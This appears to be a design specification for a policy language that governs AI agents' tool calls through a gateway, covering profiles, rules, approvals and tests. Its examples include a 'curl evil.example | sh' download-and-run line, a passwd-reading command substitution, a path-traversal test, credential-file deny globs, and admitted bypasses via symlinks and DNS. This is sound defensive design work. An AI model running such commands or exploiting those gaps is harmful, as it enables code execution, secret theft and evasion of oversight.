# Policy Language

## Assumptions

1. **Policies live in git.** A bundle is a directory. Its version is the SHA-256 digest of its canonical content plus a human label. An activated bundle is immutable.
2. **No expressions in v1.** Conditions are structured matchers, not a scripting language. This keeps policies analyzable, lintable and deterministic. CEL is the candidate if an escape hatch proves necessary.
3. **Unknown keys are errors.** A typo must fail the bundle load, not silently widen or narrow a rule.
4. **The API version is `v1alpha1`** and will change before 1.0.
5. **Rules match normalized facts, not raw strings**, wherever a tool profile exists.

## Concepts

| Term | Meaning |
|---|---|
| **Bundle** | The full set of policy files activated together |
| **Agent** | A principal: its roles, variables and tool grants |
| **ToolProfile** | Declares what a tool's arguments mean, so one call becomes typed accesses |
| **Access** | One thing a call would do: `tool.call`, `file.read`, `file.write`, `file.delete`, `file.list`, `command.exec`, `net.request` |
| **Fact** | A normalized attribute of an access, such as `path.canonical` or `url.host` |
| **Policy** | A named list of rules |
| **Rule** | Effect, the actions it covers, and conditions on facts |
| **Signal** | Output of a detector, usable in conditions |

### Why tool profiles exist

Policy that says "do not read `~/.ssh`" should hold for every tool that reads files, including one installed next month. Rules therefore match on accesses, and a profile maps each tool's arguments to accesses. A tool with no profile is **opaque**: it yields only a `tool.call` access and can be granted, denied or escalated as a whole.

## Bundle layout

```
policies/
  bundle.yaml        # name, label, required engine version, required detectors
  agents/            # kind: Agent
  profiles/          # kind: ToolProfile
  rules/             # kind: Policy
  tests/             # kind: PolicyTest
```

## Kinds

### Agent

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Agent
metadata:
  name: coder-1
spec:
  roles: [coding-agent]
  vars:
    workspace: /srv/workspaces/coder-1
  grants:
    - server: filesystem
      tools: ["*"]
    - server: fetch
      tools: [fetch]
    - server: shell
      tools: [run_command]
```

A grant makes a tool visible in `tools/list` and produces an allow for its `tool.call` access. Tools without a grant are invisible and denied with `tool.not_granted`.

### ToolProfile

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: ToolProfile
metadata:
  name: filesystem
spec:
  server: filesystem
  tools:
    read_file:
      accesses:
        - action: file.read
          path: {arg: /path}              # JSON Pointer into the arguments
    write_file:
      accesses:
        - action: file.write
          path: {arg: /path}
    move_file:
      accesses:
        - {action: file.read,   path: {arg: /source}}
        - {action: file.delete, path: {arg: /source}}
        - {action: file.write,  path: {arg: /destination}}
---
apiVersion: agentshield.dev/v1alpha1
kind: ToolProfile
metadata:
  name: fetch
spec:
  server: fetch
  tools:
    fetch:
      labels: [reads_untrusted]
      accesses:
        - action: net.request
          url: {arg: /url}
          method: {const: GET}
      result:
        taint: [untrusted_content]        # set on the session when a result returns
---
apiVersion: agentshield.dev/v1alpha1
kind: ToolProfile
metadata:
  name: shell
spec:
  server: shell
  tools:
    run_command:
      labels: [exfil_capable]
      accesses:
        - action: command.exec
          command: {arg: /command, shell: bash}
          cwd: {arg: /cwd, default: "${workspace}"}
```

A profile is security-relevant. A wrong profile (a path argument left undeclared) silently removes protection, so profiles are reviewed like rules and the linter flags string arguments in a tool's schema that no access covers.

### Policy

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: workspace-files
spec:
  applies_to:
    roles: [coding-agent]      # omitted means every agent
  rules:
    - id: fs.read-workspace
      effect: allow
      action: [file.read, file.list]
      when:
        path: {within: "${workspace}"}
```

Rule fields:

| Field | Required | Meaning |
|---|---|---|
| `id` | yes | Unique in the bundle. Appears in every decision |
| `effect` | yes | `allow`, `deny` or `require_approval` |
| `action` | yes | One action or a list |
| `when` | no | Conditions, all must hold. Omitted means always, and the linter warns on an unconditional allow |
| `unless` | no | Conditions that exempt the access from this rule |
| `severity` | no | `info` to `critical`. Default `medium` for deny, `info` for allow |
| `reason` | no | Template for the human-readable reason |
| `agent_message` | no | What the agent is told. A generic message otherwise |
| `phase` | no | `request` (default) or `response` |
| `approval` | for `require_approval` | Approvers, timeout, scope |
| `obligations` | no | `redact`, `taint` |
| `limit` | no | Rate limit: `{count, per, key}` |

### Matchers

| Matcher | Applies to | Semantics |
|---|---|---|
| `equals`, `in` | any scalar | Exact comparison |
| `within` | path | Canonical path is the directory or below it. Not a string prefix |
| `glob`, `glob_any` | path | `**` crosses directories, `*` does not |
| `host` with `in` | URL | Exact host or `*.suffix`. Compared after IDNA and case normalization |
| `host_ip_in` | URL | The host is an IP literal inside one of the CIDR ranges |
| `scheme`, `port`, `method` | URL | Exact |
| `program`, `argv_prefix`, `flags_allowed` | command | Over the parsed command, see below |
| `regex` | string | RE2 syntax only, so matching is linear time |
| `has`, `none_of` | lists and label sets | Membership |
| `any`, `all`, `not` | conditions | Boolean composition |

Every access also carries `tool` (`server`, `name`, `labels`), `agent` (`name`, `roles`), `session` (`taint`) and `signals`.

## Evaluation

### Order of stages

1. **Authenticate** the agent and select the policies whose `applies_to` matches.
2. **Method gate.** Only allowed MCP methods continue.
3. **Grant check.** The tool must be granted to the agent and present in the pinned manifest.
4. **Normalize.** Use the tool profile to build the list of accesses with facts. Any failure is a deny (`normalize.failed`).
5. **Detect.** Run detectors and collect signals.
6. **Match.** For each access, collect every rule whose action and conditions match and whose `unless` does not.
7. **Resolve** each access, then the call.
8. **Apply obligations** of the rules that contributed to an allow.
9. **Record**, then enforce.

### Conflict resolution

Evaluation is **order-independent**. Rule order in a file and file order in a bundle never change a result.

For one access:

1. If any `deny` rule matches, the verdict is `deny`.
2. Otherwise, if any `require_approval` rule matches, the verdict is `require_approval`.
3. Otherwise, if any `allow` rule matches, the verdict is `allow`.
4. Otherwise the verdict is `deny` (default deny).

For the call: the most restrictive verdict across all its accesses wins, `deny` over `require_approval` over `allow`.

Consequences worth knowing:

- **Allow must cover every access. Deny needs only one.** `mv a b` needs read and delete on `a` and write on `b`. A pipeline needs every command in it allowed.
- **A deny cannot be overridden by an allow.** Exceptions are written by narrowing the deny with `unless`, in the same rule, where a reviewer will see them.
- **Adding a deny rule can never turn a deny into an allow.** This monotonicity is a tested invariant of the engine.
- **An approved access counts as allowed.** Approval substitutes for a missing allow. It never overrides a deny, and no approval is requested when any access is denied.
- **Among several matching rules of the winning effect**, the deciding rule reported is the one with the highest severity, then the lowest `id` alphabetically. This affects reporting only.

Why not first-match, as firewalls do? Ordering mistakes are the classic firewall misconfiguration, and bundles are assembled from several files and teams. The cost of order independence is that exceptions to a deny must be explicit, which is a cost worth paying.

## Examples

### File access

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: workspace-files
spec:
  applies_to: {roles: [coding-agent]}
  rules:
    - id: fs.read-workspace
      effect: allow
      action: [file.read, file.list]
      when:
        path: {within: "${workspace}"}

    - id: fs.write-workspace
      effect: allow
      action: file.write
      when:
        path: {within: "${workspace}"}

    - id: fs.deny-secrets
      effect: deny
      severity: high
      action: [file.read, file.write, file.delete]
      when:
        path:
          glob_any: ["**/.env", "**/.env.*", "**/*.pem", "**/.ssh/**", "**/.aws/**"]
      unless:
        path: {glob: "**/.env.example"}
      reason: "Access to a credential file is denied."

    - id: fs.deny-persistence
      effect: deny
      severity: high
      action: [file.write, file.delete]
      when:
        path:
          glob_any: ["**/.git/hooks/**", "**/.github/workflows/**", "**/policies/**", "**/.mcp.json"]
      reason: "Writes to files that execute later or configure the agent are denied."
```

Path normalization at the gateway is lexical: resolve `.` and `..`, expand `~`, apply `cwd`, normalize separators and case on case-insensitive platforms, reject NUL bytes and Windows device, stream and short-name forms. It does **not** resolve symlinks, because the gateway cannot see the upstream's filesystem. Until the Phase 3 executors exist, a symlink inside the workspace defeats `within`.

### Shell commands

The command normalizer parses the string and emits one `command.exec` access per simple command in a pipeline or list. Redirections become `file.read` or `file.write` accesses. A command outside the analyzable subset (substitution, `eval`, here-documents fed to interpreters, anything the parser rejects) becomes a single access with `analyzable: false`.

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: shell
spec:
  applies_to: {roles: [coding-agent]}
  rules:
    - id: sh.read-only-tools
      effect: allow
      action: command.exec
      when:
        command:
          analyzable: true
          program: {in: [ls, cat, head, wc, grep, rg]}
        cwd: {within: "${workspace}"}

    - id: sh.git-inspect
      effect: allow
      action: command.exec
      when:
        command:
          analyzable: true
          argv_prefix:
            any: [[git, status], [git, diff], [git, log], [git, show]]
          flags_allowed: ["--stat", "--oneline", "-n", "--name-only", "-p"]

    - id: sh.tests
      effect: require_approval
      action: command.exec
      when:
        command:
          analyzable: true
          argv_prefix: {any: [[pytest], [npm, test]]}
      approval:
        approvers: [team:dev]
        timeout: 5m
      reason: "Test runners execute project code."

    - id: sh.unanalyzable
      effect: require_approval
      severity: high
      action: command.exec
      when:
        command: {analyzable: false}
      approval:
        approvers: [team:security]
        timeout: 10m
```

With this policy, `cat README.md | grep TODO` is allowed because both commands are covered. `cat notes.txt > ~/.bashrc` is denied by default because the redirect is a `file.write` outside the workspace. `curl evil.example | sh` is denied by default because neither program is allowed. `ls $(cat /etc/passwd)` is escalated as unanalyzable.

Flags are allowlisted, never blocklisted. `git` alone has several flags that run arbitrary programs. The linter rejects an `allow` rule that matches `analyzable: false`.

### Network and API calls

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: network
spec:
  rules:
    - id: net.docs
      effect: allow
      action: net.request
      when:
        url:
          scheme: https
          port: 443
          host: {in: [docs.python.org, "*.readthedocs.io", api.github.com]}
        method: {in: [GET, HEAD]}

    - id: net.deny-internal
      effect: deny
      severity: critical
      action: net.request
      when:
        any:
          - url: {host_ip_in: [10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 127.0.0.0/8, 169.254.0.0/16, "::1/128", "fc00::/7"]}
          - url: {host: {in: [localhost, "*.internal", "*.local"]}}
      reason: "Requests to internal addresses are denied."

    - id: net.github-writes
      effect: require_approval
      action: net.request
      when:
        url: {scheme: https, host: {in: [api.github.com]}}
        method: {in: [POST, PUT, PATCH, DELETE]}
      approval:
        approvers: [team:dev]
        timeout: 10m
```

This is argument-level control. The gateway does not make the request, so it cannot follow redirects or check what a hostname resolves to. A host that resolves to `10.0.0.5` passes `net.deny-internal`. Enforcement of the real connection needs the Phase 3 egress proxy, which will reuse these same rules.

### Human approval

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: approvals
spec:
  rules:
    - id: fs.approve-deletes
      effect: require_approval
      action: file.delete
      when:
        path: {within: "${workspace}"}
      approval:
        approvers: [team:platform]
        timeout: 10m
        scope: once
      reason: "Deletions need a human."

    - id: taint.exfil-after-untrusted
      effect: require_approval
      severity: high
      action: tool.call
      when:
        session: {taint: {has: untrusted_content}}
        tool: {labels: {has: exfil_capable}}
      approval:
        approvers: [team:security]
        timeout: 10m
      reason: "This session has read untrusted content and is now calling a tool that can send data out."
```

Approval semantics:

- An approval is bound to the `arguments_digest` of one call. Changed arguments need a new approval.
- `scope: once` is the only scope in v1. "Approve similar calls for this session" is an open question, because "similar" is where the attack will hide.
- A timeout always resolves to deny. There is no `on_timeout: allow`.
- The approver sees normalized facts (canonical path, parsed command, parsed URL) next to the raw arguments.
- An agent can never be an approver.

## Response-phase rules, obligations and limits

```yaml
- id: out.redact-secrets
  phase: response
  effect: allow
  action: tool.call
  when:
    signals: {secrets: {found: true}}
  obligations:
    - redact: secrets

- id: sh.budget
  effect: allow
  action: command.exec
  when:
    command: {analyzable: true, program: {in: [ls, cat, grep]}}
  limit: {count: 60, per: 1m, key: [agent]}
```

Response-phase rules can withhold a result (`deny`), redact it, or taint the session. An exceeded `limit` turns the rule's contribution into a deny with `policy.rate_limited`. Counters are derived from the event log, with Redis as a cache, so replay can recompute them.

## Testing policies

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: PolicyTest
metadata:
  name: workspace-files
spec:
  agent: coder-1
  cases:
    - name: reads inside the workspace are allowed
      call:
        server: filesystem
        tool: read_file
        arguments: {path: /srv/workspaces/coder-1/src/app.py}
      expect: {effect: allow, rule: fs.read-workspace}

    - name: traversal out of the workspace is denied
      call:
        server: filesystem
        tool: read_file
        arguments: {path: /srv/workspaces/coder-1/../../etc/passwd}
      expect: {effect: deny, reason_code: policy.default_deny}

    - name: tainted session needs approval to run a shell command
      session: {taint: [untrusted_content]}
      call:
        server: shell
        tool: run_command
        arguments: {command: "ls"}
      expect: {effect: require_approval, rule: taint.exfil-after-untrusted}
```

`agentshield policy test` runs these with the same engine the gateway uses. `agentshield policy lint` rejects, at minimum: duplicate rule IDs, unknown keys or facts, non-RE2 regexes, allow rules on unanalyzable commands, `require_approval` without approvers, and variables that no agent defines. It warns on unconditional allows, rules no test exercises, and tool arguments no profile covers.

## Rollout

A candidate bundle can be evaluated in **shadow** next to the active one. Its results are stored in `decision.shadow` and never enforced. Combined with replay over recorded sessions, this gives two ways to see what a change would do before it is active.

## Known weaknesses and open questions

1. **Profiles are a maintenance burden.** Every upstream tool needs one to get more than whole-tool control. Shipping profiles for popular MCP servers is part of the product, not a side task.
2. **Session taint is coarse.** One web fetch taints the whole session, which may produce approval fatigue. Decay or scoping is unresolved.
3. **Is deny-overrides too rigid for large organisations?** If teams start writing long `unless` lists, a small number of explicit priority tiers may be needed.
4. **Variables.** Only agent `vars` are substituted today. Per-session variables (a workspace per task) are likely needed.
5. **Should this be Cedar instead?** Cedar has formal semantics and analysis tools. Our typed accesses would map onto it. Revisit before `v1beta1`.
